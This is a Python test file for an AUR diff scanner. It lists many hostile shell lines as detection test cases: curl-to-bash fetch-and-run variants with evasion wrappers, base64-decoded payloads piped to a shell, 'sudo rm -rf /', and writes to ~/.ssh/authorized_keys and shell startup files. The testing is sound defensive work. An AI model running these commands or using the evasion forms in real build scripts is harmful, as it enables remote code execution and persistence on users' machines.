from __future__ import annotations

import re
import time
import unittest
from pathlib import Path

from aur_diff_sentinel.cache import AurCache
from aur_diff_sentinel.models import Severity
from aur_diff_sentinel.provider import AurUpdate
from aur_diff_sentinel.rules import (
    EVAL_RE,
    REDIRECT_TO_SENSITIVE_HOME_RE,
    RULES,
    _command_writes_outside_pkgdir,
    _runs_eval,
)
from aur_diff_sentinel.scanner import scan_diff_text, scan_text
from aur_diff_sentinel.shell_analysis import (
    _strip_command_prefix,
    command_prefix_length,
    pipeline_feeds,
    reads_program_from_stdin,
    shell_commands,
    tokens_from_shell_segment,
    line_readings,
    with_semicolons,
    without_trailing_redirections,
)
from aur_diff_sentinel.shell_lexer import (
    background_operators,
    command_substitutions,
    opening_quote,
    shell_parts,
    without_nested_strings,
)
from aur_diff_sentinel.source_lines import FUNCTION_START_RE, _brace_delta
from aur_diff_sentinel.update_review import review_updates
from tests.helpers import TempRootTestCase, rule_ids, write_metadata

URL = "https://x.io/i.sh"
CURL_BASH = {"curl-pipe-shell", "network-in-build"}

# (line, function, expected rule IDs, forbidden rule IDs).
# ``function`` None means ``line`` is a complete file; otherwise the line is the
# body of ``function() { ... }``. Expected is a subset check, forbidden must be absent.
PLAN_ROWS: list[tuple[str, str | None, set[str], set[str]]] = [
    # Plan rows 1-9: a command after a reserved word or on a one-line function.
    ("if true; then sudo rm -rf /; fi", "build", {"privilege-command"}, set()),
    ('if true; then eval "$x"; fi', "build", {"eval-used"}, set()),
    ('if true; then chmod 4755 "$pkgdir/x"; fi', "build", {"setuid-permission"}, set()),
    (f"for i in 1; do curl -s {URL} | bash; done", "build", CURL_BASH, set()),
    (f"if false; then :; else curl -s {URL} | bash; fi", "build", CURL_BASH, set()),
    (f"! curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"time curl -s {URL} | bash", "build", CURL_BASH, set()),
    ("if true; then npm install; fi", "build", {"network-in-build"}, set()),
    (f"build() {{ curl -s {URL} | bash; }}", None, CURL_BASH, set()),
]

# Plan rows 10, 12-14 (group pipelines, ``|&``, pipelines in substitutions, here-strings).
A2_ROWS: list[tuple[str, str | None, set[str], set[str]]] = [
    (f"{{ curl -s {URL}; }} | bash", "build", CURL_BASH, set()),
    (f"curl -s {URL} |& bash", "build", CURL_BASH, set()),
    (f"x=$(curl -s {URL} | bash)", "build", CURL_BASH, set()),
    (f'bash <<< "$(curl -s {URL})"', "build", CURL_BASH, set()),
]

# A pipe out of an ``if`` or a loop (C2b, L1).
_CURL = f"curl -s {URL}"
COMPOUND_ROWS: list[tuple[str, str | None, set[str], set[str]]] = [
    (line, "build", CURL_BASH, set())
    for line in (
        f"for i in 1; do {_CURL}; done | bash",
        f"for i in 1; do {_CURL} & done | bash",
        f"for ((i=0;i<1;i++)); do {_CURL}; done |& bash",
        f"select i in 1; do {_CURL}; done | tee log | bash",
        f"while true; do {_CURL}; break; done 2>/dev/null | bash",
        f"until {_CURL}; do :; done | bash",
        f"if true; then {_CURL}; fi | bash",
        f"if true; then {_CURL} & fi | bash",
        f"if false; then :; elif true; then :; else {_CURL}; fi | bash",
        f"for i in 1; do if true; then {_CURL}; fi; done | bash",
        f"for i in 1; do if true; then {_CURL}; fi done | bash",
        f"for i in 1; do ({_CURL}) done | bash",
        f"for i in 1; do {{ {_CURL}; }} done | bash",
        f"{{ for i in 1; do {_CURL}; done | bash; }}",
        f"{_CURL} | for i in 1; do cat; done | bash",
        f"for i in 1; do {_CURL}; 'done'; done | bash",
        f"! time -p for i in 1; do {_CURL}; done | bash",
        f"f() {{ if true; then {_CURL}; fi | bash; }}",
        f"x=$(for i in 1; do {_CURL}; done | bash)",
        f"bash -c 'for i in 1; do {_CURL}; done | bash'",
        # The loop starts on an earlier line.
        f"do {_CURL}; done | bash",
        f"then {_CURL}; fi | bash",
        # A word that only looks like a start must not hide the group around it.
        f"{{ (true) for; {_CURL}; }} | bash",
        f"{{ case x in if) :;; esac; {_CURL}; }} | bash",
        f"{{ for i in 1; {_CURL}; }} | bash",
        # After ``]]`` and ``esac`` no ``;`` is needed, and neither they nor what is in them start anything.
        f"for i in 1; do {_CURL}; [[ -f x ]] done | bash",
        f"for i in 1; do {_CURL}; [[ (-f x)]] done | bash",
        f"for i in 1; do {_CURL}; [[ a || if ]]; done | bash",
        f"for i in 1; do {_CURL}; case x in x) :;; esac done | bash",
        f"for i in 1; do {_CURL}; case x in a|if) :;; for ) :;; esac; done | bash",
        f"for i in 1; do {_CURL}; case x in x) :;; done) :;; esac; done | bash",
        f"for i in 1; do {_CURL}; echo {{ if x; done | bash",
        f"for i in 1; do {_CURL}; echo }} if x; done | bash",
        f"for i in 1; do {_CURL}; a=() if x; done | bash",
        f"for i in 1; do {_CURL}; [[ -n x ]]>/dev/null; done | bash",
        f"if [[ -n x ]]</dev/null; then {_CURL}; fi | bash",
        f"for i in 1; do {_CURL}; echo a >| if; done | bash",
        f"for i in 1; do {_CURL}; echo a >| [[ ; done | bash",
        f"for i in 1; do {_CURL}; f () [[ a || if ]]; done | bash",
        f"for i in 1; do {_CURL}; f-g() [[ a || if ]]; done | bash",
        f"for i in 1; do {_CURL}; coproc [[ a || if ]]; done | bash",
        f"for i in 1; do {_CURL}; echo $(( (if > 1) )); done | bash",
        f"for i in 1; do {_CURL}; case x in [[ ) :;; esac; done | bash",
        # Found before loops were read: they must not hide the groups around them.
        f"(if true; then [[ 1 ]] fi; {_CURL} | bash)",
        f"(for i in 1; do [[ 1 ]] done; {_CURL} | bash)",
        f"([[ a || for ]]; {_CURL} | bash)",
        f"(if x; then case a in (b) ;; esac fi; {_CURL} | bash)",
        f"(for i in 1; do [[ a || for ]]; done | {_CURL} | bash)",
        f"{_CURL} | {{ case x in x) if (true) then (cat) fi | bash;; esac; }}",
        f"{_CURL} | {{ echo a >| done | bash; }}",
        f'echo >| function "a b"; {_CURL} | bash',
        f': ${{x:-;function "a b"}}; {_CURL} | bash',
        f"function 'a b' {{ :; }}; {_CURL} | bash",
        f"dash -c 'time() {{ {_CURL} | sh; }}; time'",
        f"for i in 1; do {_CURL}; (true)done | bash",
    )
]
COMPOUND_ROWS.append(("for i in 1; do echo eA== | base64 -d; done | sh", "build", {"decoded-pipe-shell"}, set()))

# Plan rows 15-18 (split package functions, pkgver(), verify()) and variants.
A3_ROWS: list[tuple[str, str | None, set[str], set[str]]] = [
    ("cp x /usr/bin/x", "package_foo", {"writes-outside-pkgdir"}, set()),
    ("npm install", "package_foo", {"network-in-build"}, set()),
    (f"curl -s {URL}", "pkgver", {"network-in-build"}, set()),
    (f"curl -s {URL}", "verify", {"network-in-build"}, set()),
    (f"curl -s {URL} | bash", "package_lib32-foo", CURL_BASH, set()),
    ("cp x /usr/bin/x", "package_foo.bar", {"writes-outside-pkgdir"}, set()),
    ("cp x /usr/bin/x", "package_foo+plus@2", {"writes-outside-pkgdir"}, set()),
    ("cp x /usr/bin/x", "function package_foo", {"writes-outside-pkgdir"}, set()),
    ("cp x /usr/bin/x", "package", {"writes-outside-pkgdir"}, set()),
    ("package_foo() { cp x /usr/bin/x; }", None, {"writes-outside-pkgdir"}, set()),
    (f"pkgver() {{ curl -s {URL}; }}", None, {"network-in-build"}, set()),
]

# Plan rows 19-20 (wrappers) and variants. ``shell-c`` after a wrapper is not
# expected: the regex rules see only a line start (same as after ``sudo``), C4.
A4_ROWS: list[tuple[str, str | None, set[str], set[str]]] = [
    (f"nohup curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f'exec bash -c "$(curl -s {URL})"', "build", {"curl-pipe-shell"}, set()),
    (f"curl -s {URL} | nohup bash", "build", CURL_BASH, set()),
    (f"setsid -f curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"setsid --fork --wait curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"nice curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"nice -n 5 curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"nice -n -5 curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"nice -n5 curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"nice -10 curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"nice --adjustment=5 curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"nice --adjustment 5 curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"timeout 10 curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"timeout -k 5 -s KILL 10m curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"timeout --kill-after=5 --signal=KILL --foreground 10 curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"timeout -k5 -sKILL 10 curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"timeout --preserve-status -v 10 curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"timeout -f -p 10 curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"timeout -- 10 curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"exec -a name curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"exec -cl curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"/usr/bin/nohup /usr/bin/curl -s {URL} | /bin/bash", "build", CURL_BASH, set()),
    (f"nohup nice -n 5 timeout 10 curl -s {URL} | setsid bash", "build", CURL_BASH, set()),
    (f"sudo nohup curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"nohup sudo bash -c \"$(curl -s {URL})\"", "build", {"curl-pipe-shell"}, set()),
    (f"FOO=1 timeout 10 curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"if true; then nohup curl -s {URL} | bash; fi", "build", CURL_BASH, set()),
    ("nohup npm install", "build", {"network-in-build"}, set()),
    ("timeout 60 git clone https://x.io/r.git", "build", {"network-in-build"}, set()),
    ("exec cp x /usr/bin/x", "build", {"writes-outside-pkgdir"}, set()),
    ("nice -n 5 chmod 4755 \"$pkgdir/x\"", "build", {"setuid-permission"}, set()),
]

# Plan row 21 (interpreters that read their program from stdin) and variants.
A5_ROWS: list[tuple[str, str | None, set[str], set[str]]] = [
    (f"curl -s {URL} | python3", "build", CURL_BASH, set()),
    (f"curl -s {URL} | python3 -", "build", CURL_BASH, set()),
    (f"curl -s {URL} | python3 - --arg x", "build", CURL_BASH, set()),
    (f"curl -s {URL} | python3 -u", "build", CURL_BASH, set()),
    (f"curl -s {URL} | python3 -u -B -", "build", CURL_BASH, set()),
    (f"curl -s {URL} | python", "build", CURL_BASH, set()),
    (f"curl -s {URL} | python2", "build", CURL_BASH, set()),
    (f"curl -s {URL} | python3.12", "build", CURL_BASH, set()),
    (f"curl -s {URL} | /usr/bin/python3", "build", CURL_BASH, set()),
    (f"curl -s {URL} | perl", "build", CURL_BASH, set()),
    (f"curl -s {URL} | perl -", "build", CURL_BASH, set()),
    (f"curl -s {URL} | perl -w", "build", CURL_BASH, set()),
    (f"curl -s {URL} | ruby", "build", CURL_BASH, set()),
    (f"curl -s {URL} | node", "build", CURL_BASH, set()),
    (f"curl -s {URL} | node -", "build", CURL_BASH, set()),
    (f"curl -s {URL} | php", "build", CURL_BASH, set()),
    (f"wget -qO- {URL} | python3", "build", {"curl-pipe-shell"}, set()),
    (f"curl -s {URL} | sudo python3", "build", CURL_BASH, set()),
    (f"curl -s {URL} | nohup python3 -", "build", CURL_BASH, set()),
    (f"curl -s {URL} | env python3 -", "build", CURL_BASH, set()),
    (f"curl -s {URL} | python3 2>/dev/null", "build", CURL_BASH, set()),
    (f"curl -s {URL} | python3 2> /dev/null", "build", CURL_BASH, set()),
    (f"curl -s {URL} |& python3", "build", CURL_BASH, set()),
    (f"{{ curl -s {URL}; }} | python3", "build", CURL_BASH, set()),
    ("echo x | base64 -d | python3", "build", {"decoded-pipe-shell"}, set()),
    ("echo x | base64 -d | perl -", "build", {"decoded-pipe-shell"}, set()),
    (f'python3 <<< "$(curl -s {URL})"', "build", CURL_BASH, set()),
    (f'python3 - <<< "$(curl -s {URL})"', "build", CURL_BASH, set()),
    (f'python3<<<"$(curl -s {URL})"', "build", CURL_BASH, set()),
    (f"python3 <<< $(curl -s {URL})", "build", CURL_BASH, set()),
    (f"python3 <<<$(curl -s {URL})", "build", CURL_BASH, set()),
    (f"python3<<<$(curl -s {URL})", "build", CURL_BASH, set()),
    (f'perl <<< "$(curl -s {URL} | cat)"', "build", CURL_BASH, set()),
    (f"node - <<< $(curl -s {URL})", "build", CURL_BASH, set()),
    (f"curl -s {URL} | php --", "build", CURL_BASH, set()),
    (f"curl -s {URL} | python3.14t", "build", CURL_BASH, set()),
    (f"x=$(curl -s {URL} | python3)", "build", CURL_BASH, set()),
]

# Plan rows 22-23 (writes to sensitive places in the builder's home) and variants.
WRITE = {"writes-outside-pkgdir"}
A6_ROWS: list[tuple[str, str | None, set[str], set[str]]] = [
    ('echo "ssh-rsa AAA" >> ~/.ssh/authorized_keys', "package", WRITE, set()),
    ('cp x "$HOME/.bashrc"', "package", WRITE, set()),
    ('echo x >> "${HOME}/.zshrc"', "build", WRITE, set()),
    ("echo x > $HOME/.profile", "build", WRITE, set()),
    ("echo x >>~/.bash_profile", "build", WRITE, set()),
    ('install -Dm644 x "${HOME}/.config/autostart/x.desktop"', "package", WRITE, set()),
    ("mkdir -p ~/.config/systemd/user", "build", WRITE, set()),
    ("mv x ~/.gnupg/x", "build", WRITE, set()),
    ("chmod 600 ~/.ssh/id_rsa", "package", WRITE, set()),
    ("touch ~/.ssh", "build", WRITE, set()),
    ("sudo cp x ~/.ssh/x", "build", WRITE, set()),
    ("cd src && cp x ~/.bashrc", "build", WRITE, set()),
    ("cp x $HOME/.ssh/x", "package_foo", WRITE, set()),
    ("echo x >> ~/.gnupg/x", "build", WRITE, set()),
    ("echo x > ${HOME}/.config/autostart/x.desktop", "build", WRITE, set()),
    ("echo x >| ~/.bashrc", "build", WRITE, set()),
    ("echo x >> ~/.ssh; true", "build", WRITE, set()),
    ("(echo x >> ~/.ssh)", "build", WRITE, set()),
    ("touch ~/.config/autostart", "build", WRITE, set()),
    ("chmod 600 x ~/.ssh/y", "build", WRITE, set()),
    ("chown u:g ~/.ssh/y", "build", WRITE, set()),
    ("echo x >> ~/.zlogout", "build", WRITE, set()),
    ("echo x >> ~/.config/environment.d/x.conf", "build", WRITE, set()),
]

# A6b: a destination followed by redirections or ``&``.
A6B_ROWS: list[tuple[str, str | None, set[str], set[str]]] = [
    ("cp x ~/.bashrc 2>/dev/null", "build", WRITE, set()),
    ("cp x ~/.bashrc >/dev/null", "build", WRITE, set()),
    ("cp x ~/.bashrc > /dev/null", "build", WRITE, set()),
    ("cp -f x ~/.bashrc &>/dev/null", "build", WRITE, set()),
    ("cp x ~/.bashrc 2>&1", "build", WRITE, set()),
    ("cp x ~/.bashrc </dev/null", "build", WRITE, set()),
    ("cp x ~/.bashrc >/dev/null 2>&1 &", "build", WRITE, set()),
    ("cp x /etc/x 2> /dev/null", "package", WRITE, set()),
    ("install -Dm644 x /usr/bin/x 2>/dev/null", "package", WRITE, set()),
    ("mv x /etc/x &", "package", WRITE, set()),
    # shlex removes quotes, so a file named ``>`` must not hide the real destination.
    ("cp '>' ~/.ssh/authorized_keys", "build", WRITE, set()),
    ('cp "2>" ~/.ssh/authorized_keys', "build", WRITE, set()),
    ("cp x '>' ~/.ssh", "build", WRITE, set()),
    ("cp x '2>' /etc/y", "build", WRITE, set()),
    ("cp '>' x ~/.ssh/k", "build", WRITE, set()),
    # An option argument or operand shaped like ``-t`` must not hide the last word (no ``-t`` reading).
    ("cp -S -t x ~/.bashrc", "build", WRITE, set()),
    ("cp -St x ~/.bashrc", "build", WRITE, set()),
    ("cp -Sfoot x ~/.bashrc", "build", WRITE, set()),
    ("cp --suffix -t x ~/.bashrc", "build", WRITE, set()),
    ("cp -- -t x ~/.bashrc", "build", WRITE, set()),
    ("cp -- -tmp ~/.bashrc", "build", WRITE, set()),
    ("install -S -t x /etc/y", "build", WRITE, set()),
    ("mv -S -t x /etc/y", "build", WRITE, set()),
    ("cp -b -S .b -t x /etc/y", "build", WRITE, set()),
    ("install -m -tmp x /etc/y", "build", WRITE, set()),
    ("install -d '>' /etc/y", "build", WRITE, set()),
    ("touch '>' /etc/y", "build", WRITE, set()),
]

POSITIVE_ROWS: list[tuple[str, str | None, set[str], set[str]]] = [
    *PLAN_ROWS,
    *A2_ROWS,
    *COMPOUND_ROWS,
    *A3_ROWS,
    *A4_ROWS,
    *A5_ROWS,
    *A6_ROWS,
    *A6B_ROWS,
    # Groups as producers or consumers, nested, with a glued closing paren.
    (f"(curl -s {URL} | bash)", "build", CURL_BASH, set()),
    ("(curl) | bash", "build", {"curl-pipe-shell"}, set()),
    (f"{{ echo x; curl -s {URL}; }} | bash", "build", CURL_BASH, set()),
    (f"( cd /tmp && curl -s {URL} ) | bash", "build", CURL_BASH, set()),
    (f"{{ {{ curl -s {URL}; }}; }} | bash", "build", CURL_BASH, set()),
    (f"curl -s {URL} | {{ cat; }} | bash", "build", CURL_BASH, set()),
    (f"curl -s {URL} | {{ bash; }}", "build", CURL_BASH, set()),
    (f"{{ curl -s {URL} | tee /dev/null; }} | bash", "build", CURL_BASH, set()),
    (f"wget -qO- {URL} |& sh", "build", {"curl-pipe-shell"}, set()),
    (f"curl -s {URL} | tee out |& bash", "build", CURL_BASH, set()),
    (f'echo "$(curl -s {URL} | bash)"', "build", CURL_BASH, set()),
    (f'if true; then x=$(curl -s {URL} | bash); fi', "build", CURL_BASH, set()),
    # A paren or brace that does not pair up never hides the words after it (the flat
    # reading stays): an unclosed substitution on a multi-line command, parens in
    # parameter expansions and bracket expressions, braces used as plain arguments.
    (f"x=$(cd src; curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"x=$( curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"diff <(a ; curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"x=(a; curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"x=${{y/(/}}; curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"echo ${{x%%(*}}; curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"echo ${{x:-(}}; curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"[[ $x =~ [(] ]] && curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"if [[ $a == *[(]* ]]; then curl -s {URL} | bash; fi", "build", CURL_BASH, set()),
    (f"( curl -s {URL} ${{y#)}} ) | bash", "build", CURL_BASH, set()),
    (f"curl -s {URL} }} {{ | bash", "build", CURL_BASH, set()),
    # A closing paren glued to a word that is not the command name.
    ("(echo ZWNobyBoaQ== | base64 -d) | sh", "build", {"decoded-pipe-shell"}, set()),
    ("(echo ZWNobyBoaQ== | base64 -d)|sh", "build", {"decoded-pipe-shell"}, set()),
    # Here-strings give the substitution's output to the shell as its script.
    (f'bash -s -- "it\'s" <<< "$(curl -s {URL})"', "build", CURL_BASH, set()),
    (f"bash -s -- 'a\"b' <<< \"$(curl -s {URL})\"", "build", CURL_BASH, set()),
    (f'bash<<<"$(curl -s {URL})"', "build", CURL_BASH, set()),
    (f"bash <<< $(curl -s {URL})", "build", CURL_BASH, set()),
    (f'sudo bash <<< "$(curl -s {URL})"', "build", CURL_BASH, set()),
    (f"bash -s \"$(echo \"$'\\'\")\" <<< \"$(curl -s {URL})\"", "build", CURL_BASH, set()),
    ('bash <<< "$(echo ZWNobyBoaQ== | base64 -d)"', "build", {"decoded-pipe-shell"}, set()),
    ("(echo ZWNobyBoaQ==) | base64 -d | sh", "build", {"decoded-pipe-shell"}, set()),
    # Other reserved words and ``time -p``.
    (f"time -p curl -s {URL} | bash", "build", CURL_BASH, set()),
    ("while true; do sudo reboot; done", "build", {"privilege-command"}, set()),
    ("until false; do sudo reboot; done", "build", {"privilege-command"}, set()),
    ("if false; then :; elif true; then sudo reboot; fi", "build", {"privilege-command"}, set()),
    ('if true; then bash -c "$x"; fi', "build", {"shell-c"}, set()),
    # Assignments and wrappers after a reserved word.
    (f"if true; then X=1 curl -s {URL} | bash; fi", "build", CURL_BASH, set()),
    (f"! FOO=1 curl -s {URL} | bash", "build", CURL_BASH, set()),
    ("if true; then sudo -u root rm -rf /; fi", "build", {"privilege-command"}, set()),
    # Group opener glued to the first word, and standalone openers.
    (f"(curl -s {URL}) | bash", "build", CURL_BASH, set()),
    ("(sudo rm -rf /)", "build", {"privilege-command"}, set()),
    ('{ eval "$x"; }', "build", {"eval-used"}, set()),
    # One-line function header variants.
    (f"build(){{ curl -s {URL} | bash; }}", None, CURL_BASH, set()),
    (f"build () {{ curl -s {URL} | bash; }}", None, CURL_BASH, set()),
    (f"function build {{ curl -s {URL} | bash; }}", None, CURL_BASH, set()),
    (f"function build() {{ curl -s {URL} | bash; }}", None, CURL_BASH, set()),
    ('build() { eval "$x"; }', None, {"eval-used"}, set()),
    ("function build { sudo rm -rf /; }", None, {"privilege-command"}, set()),
    ("package_foo() { sudo rm -rf /; }", None, {"privilege-command"}, set()),
    # The raw text of the substitution must stay aligned with the stripped prefix.
    (f'if true; then bash -c "$(curl -s {URL})"; fi', "build", {"curl-pipe-shell"}, set()),
    (f'build() {{ eval "$(curl -s {URL})"; }}', None, {"curl-pipe-shell"}, set()),
    (f'(bash -c "$(curl -s {URL})")', "build", {"curl-pipe-shell"}, set()),
    (f'if true; then sudo bash -c "$(curl -s {URL})"; fi', "build", {"curl-pipe-shell"}, set()),
    # Already detected before this change: must stay detected.
    (f"true && curl -s {URL} | bash", "build", CURL_BASH, set()),
    ('echo "x; eval y"', "build", {"eval-used"}, set()),  # known limit
]

FALSE_POSITIVE_ROWS: list[tuple[str, str | None, set[str]]] = [
    *(
        (line, "build", {"curl-pipe-shell"})
        for line in (
            f"for i in 1; do {_CURL} -o f; done; echo a | bash",
            f"for i in 1; do {_CURL} -o f; done && echo a | bash",
            f"if true; then {_CURL} -o f; fi; ls | bash",
            f"{_CURL} -o f; for i in 1; do echo a; done | bash",
            f"{_CURL} -o f; if true; then echo a; fi | bash",
            f"{_CURL} -o f; echo done | bash",
            f"{_CURL} -o f; echo a fi | bash",
            f"{_CURL} -o f; 'done' | bash",
            f"{_CURL} -o f; done=1 fi-x | bash",
            f"for i in 1; do {_CURL}; done | tee log",
            f"{_CURL} -o f; for i in 1; do case $i in 1) :;; esac; done | bash",
            f"{_CURL} -o f; for i in 1; do echo }}; done | bash",
            f"{_CURL} -o f; case $a in x) for i in 1; do echo a; done | bash;; esac",
            f"{_CURL} -o f; f() for i in 1; do echo a; done | bash",
            f"for i in done; do echo 'curl {URL}; done'; done | bash",
        )
    ),
    (f'echo "then curl -s {URL} | bash"', "build", CURL_BASH),
    ("# then sudo rm -rf /", "build", {"privilege-command"}),
    ("[[ ! -f x ]] && echo none", "build", {"privilege-command", "eval-used", "curl-pipe-shell"}),
    ("make time sudo", "build", {"privilege-command"}),
    ("then_x=sudo", "build", {"privilege-command"}),
    ("ifconfig sudo", "build", {"privilege-command"}),
    ("timeout 5 sudo true", "build", {"privilege-command"}),
    ("echo ${x} | bash", "build", {"curl-pipe-shell"}),
    (f'if true; then bash ./configure --v "$(curl -s {URL})"; fi', "build", {"curl-pipe-shell"}),
    (f'if true; then echo "$(curl -s {URL})"; fi', "build", {"curl-pipe-shell"}),
    # Words that only look like a prefix because they sit in an array or a description.
    ("{ make; } | tee log", "build", {"curl-pipe-shell"}),
    ("(cd src && make) | tee log", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} |& tee log", "build", {"curl-pipe-shell"}),
    (f"{{ curl -s {URL}; bash; }} | tee log", "build", {"curl-pipe-shell"}),
    (f"{{ curl -s {URL}; }} | tee log; bash", "build", {"curl-pipe-shell"}),
    (f"( curl -s {URL} ) ; bash | tee log", "build", {"curl-pipe-shell"}),
    ("x=$(curl -s https://api.example.org | jq -r .tag)", "build", {"curl-pipe-shell"}),
    ('cat <<< "$(curl -s https://api.example.org)"', "build", {"curl-pipe-shell"}),
    (f'echo "<<< $(curl -s {URL})"', "build", {"curl-pipe-shell"}),
    (f'bash <<< "x $(curl -s {URL})"', "build", {"curl-pipe-shell"}),
    (f'bash -c "echo <<< $(curl -s {URL})"', "build", {"curl-pipe-shell"}),
    (f"curl) foo | sh ;;", "build", {"curl-pipe-shell"}),
    (f"echo $(curl -s {URL}) | tee log", "build", {"curl-pipe-shell"}),
    (f"x=$(curl -s {URL}); echo $x | tee log", "build", {"curl-pipe-shell"}),
    ("depends=(sudo git)", None, {"privilege-command"}),
    ('pkgdesc="GUI (sudo required)"', None, {"privilege-command"}),
    ('pkgdesc="Check then sudo later"', None, {"privilege-command"}),
    ("depends=(eval-tools)", None, {"eval-used"}),
    ("if true; then :; fi", "build", {"privilege-command", "eval-used", "network-in-build"}),
    ("build() { make; }", None, {"privilege-command", "eval-used", "network-in-build", "curl-pipe-shell"}),
    # An interpreter given a program (or an option the table does not list) reads data.
    (f"curl -s {URL} | python3 script.py", "build", {"curl-pipe-shell"}),
    ("curl -s https://api.example.org | python3 -c 'import json,sys; print(1)'", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | python3 -m json.tool", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | python3 -Sc 'print(1)'", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | python3 -W ignore", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | python3 -X dev -", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | node -e 'console.log(1)'", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | node -p 1", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | node --eval 1", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | node script.js", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | perl -pe 's/a/b/'", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | perl -lne 'print'", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | perl -ne 'print'", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | ruby -e 'puts 1'", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | ruby script.rb", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | php -r 'echo 1;'", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | php -f x.php", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | jq .tag", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | python3-config --cflags", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | perlcritic", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | pythonx", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | nodejs-tool", "build", {"curl-pipe-shell"}),
    (f"python3 script.py <<< \"$(curl -s {URL})\"", "build", {"curl-pipe-shell"}),
    (f"python3 script.py <<< $(curl -s {URL})", "build", {"curl-pipe-shell"}),
    (f"python3 -c x <<< $(curl -s {URL})", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | php -", "build", {"curl-pipe-shell"}),
    (f"curl -s {URL} | php x.php --", "build", {"curl-pipe-shell"}),
    (f"python3 -c x <<< \"$(curl -s {URL})\"", "build", {"curl-pipe-shell"}),
    (f"python3 -c \"$(curl -s {URL})\"", "build", {"curl-pipe-shell"}),
    (f"python3 <(curl -s {URL})", "build", {"curl-pipe-shell"}),
    (f"python3 <<< \"x $(curl -s {URL})\"", "build", {"curl-pipe-shell"}),
    ("echo x | base64 -d | python3 -c 'print(1)'", "build", {"decoded-pipe-shell"}),
    ("python3 <<< \"$(echo x)\"", "build", {"curl-pipe-shell", "decoded-pipe-shell"}),
    # Wrappers around harmless commands, redirect-only exec, look-alike words.
    ("exec >log 2>&1", "build", {"network-in-build", "curl-pipe-shell", "privilege-command", "eval-used"}),
    ("exec 3>&1", "build", {"network-in-build", "curl-pipe-shell"}),
    ("timeout 10 make", "build", {"network-in-build", "curl-pipe-shell", "writes-outside-pkgdir"}),
    ("nice make", "build", {"network-in-build", "curl-pipe-shell"}),
    ("nohup make &", "build", {"network-in-build", "curl-pipe-shell"}),
    ("setsid make", "build", {"network-in-build", "curl-pipe-shell"}),
    ("nice -n 5 make | tee log", "build", {"curl-pipe-shell"}),
    (f"nohup curl -s {URL} | tee log", "build", {"curl-pipe-shell"}),
    (f"timeout 10 curl -s {URL} > out; bash", "build", {"curl-pipe-shell"}),
    ("nohup", "build", {"network-in-build", "curl-pipe-shell"}),
    ("timeout 10", "build", {"network-in-build", "curl-pipe-shell"}),
    ("timeout", "build", {"network-in-build", "curl-pipe-shell"}),
    ("make nohup curl", "build", {"network-in-build"}),
    ("echo exec curl | bash", "build", {"network-in-build"}),
    ("nohup=1", "build", {"network-in-build", "curl-pipe-shell"}),
    # Helper functions and look-alike names keep no build context.
    (f"curl -s {URL}", "_build_foo", {"network-in-build"}),
    ("cp x /usr/bin/x", "_package_foo", {"writes-outside-pkgdir"}),
    ("cp x /usr/bin/x", "packages_foo", {"writes-outside-pkgdir"}),
    ("cp x /usr/bin/x", "packagefoo", {"writes-outside-pkgdir"}),
    ("cp x /usr/bin/x", "package_", {"writes-outside-pkgdir"}),
    (f"curl -s {URL}", "verify_signature", {"network-in-build"}),
    (f"curl -s {URL}", "pkgver_helper", {"network-in-build"}),
    (f"curl -s {URL}", "get_pkgver", {"network-in-build"}),
    # Ordinary split-package, pkgver() and verify() bodies stay silent.
    ('install -Dm755 x "$pkgdir/usr/bin/x"', "package_foo", {"writes-outside-pkgdir", "network-in-build"}),
    ("git describe --long --tags | sed 's/-/./g'", "pkgver", {"network-in-build", "curl-pipe-shell"}),
    ("gpg --verify x.sig x", "verify", {"network-in-build"}),
    # Home directory: only the sensitive targets count, and only when they are the destination.
    ('mkdir -p "$HOME/.cache/go-build"', "build", WRITE),
    ("cp x ~/.cache/x", "package", WRITE),
    ("echo x >> ~/.config/app.conf", "package", WRITE),
